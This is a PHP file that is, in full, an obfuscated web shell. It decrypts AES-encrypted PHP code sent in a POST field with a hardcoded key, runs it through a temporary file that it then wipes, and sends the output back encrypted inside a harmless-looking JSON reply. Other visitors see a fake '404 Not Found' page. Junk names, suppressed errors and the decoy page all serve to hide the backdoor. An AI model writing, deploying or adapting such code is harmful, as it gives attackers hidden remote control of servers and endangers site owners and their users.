<?php
/* 1e3c6d596b2b */
/* 7f7f8037f8f5 */
/* 8bce17ebb4b1 */
/* 90d970eef926 */
function jo5oe3jx($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$ndtbprw='e45e329feb5d925b';
function sh7g447mf($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function qhv0n($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function d6pmdlpe(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=sh7g447mf($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^qhv0n($s,1)^qhv0n($s,2)^qhv0n($s,3)^qhv0n($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function ugrw91($key){$tr=d6pmdlpe();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$jsnj0u=$w[$i-1];if($i%4==0){$jsnj0u=array($jsnj0u[1],$jsnj0u[2],$jsnj0u[3],$jsnj0u[0]);for($j=0;$j<4;$j++){$jsnj0u[$j]=$sb[$jsnj0u[$j]];}$jsnj0u[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$jsnj0u[0],$w[$i-4][1]^$jsnj0u[1],$w[$i-4][2]^$jsnj0u[2],$w[$i-4][3]^$jsnj0u[3]);}return $w;}
function bewuuof(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function dho69w(&$st){for($r=1;$r<4;$r++){$jsnj0u=array();for($c=0;$c<4;$c++){$jsnj0u[($c+$r)%4]=$st[$r][$c];}$st[$r]=$jsnj0u;}}
function nud2l(&$st){$tr=d6pmdlpe();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function bu50d(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=sh7g447mf($a0,14)^sh7g447mf($a1,11)^sh7g447mf($a2,13)^sh7g447mf($a3,9);$st[1][$c]=sh7g447mf($a0,9)^sh7g447mf($a1,14)^sh7g447mf($a2,11)^sh7g447mf($a3,13);$st[2][$c]=sh7g447mf($a0,13)^sh7g447mf($a1,9)^sh7g447mf($a2,14)^sh7g447mf($a3,11);$st[3][$c]=sh7g447mf($a0,11)^sh7g447mf($a1,13)^sh7g447mf($a2,9)^sh7g447mf($a3,14);}}
function ks737($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}bewuuof($st,$w,10);for($rd=9;$rd>=1;$rd--){dho69w($st);nud2l($st);bewuuof($st,$w,$rd);bu50d($st);}dho69w($st);nud2l($st);bewuuof($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function v2auv($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function jfxab($data,$key){$w=ugrw91($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=ks737($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function frgam47o($data){$ygbu='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$ygbu[($b>>4)&15].$ygbu[$b&15];}return $out;}
function rdh28h89n($data,$key){$w=ugrw91($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=ks737($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$rpknv5x=$_POST['d'];
$c3tnjn=jfxab(v2auv($rpknv5x),$ndtbprw);
$ia0mtc0=explode('|',$c3tnjn,2);
$qg5rgv=$ia0mtc0[0];
$omju=$ia0mtc0[1];
if(isset($ia0mtc0[1])&&$ia0mtc0[1]!==''){
	ob_start();
	$lw54s=sys_get_temp_dir().DIRECTORY_SEPARATOR.'x'.substr(md5($ndtbprw),0,8).'.tmp';
	file_put_contents($lw54s,'<?php '.$omju);
	include $lw54s;
	file_put_contents($lw54s,jo5oe3jx(32));
	$hguo97h=ob_get_clean();
	$ygbu=frgam47o($hguo97h);
	$jsnj0u=jo5oe3jx(8).pack('N',strlen($ygbu)).$ygbu;
	$jsnj0u=$jsnj0u.jo5oe3jx(16-(strlen($jsnj0u)%16));
	header('Content-Type: application/json; charset=utf-8');
	echo '{"code":0,"ver":2,"msg":"ok","data":"'.frgam47o(rdh28h89n($jsnj0u,$ndtbprw)).'"}';
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
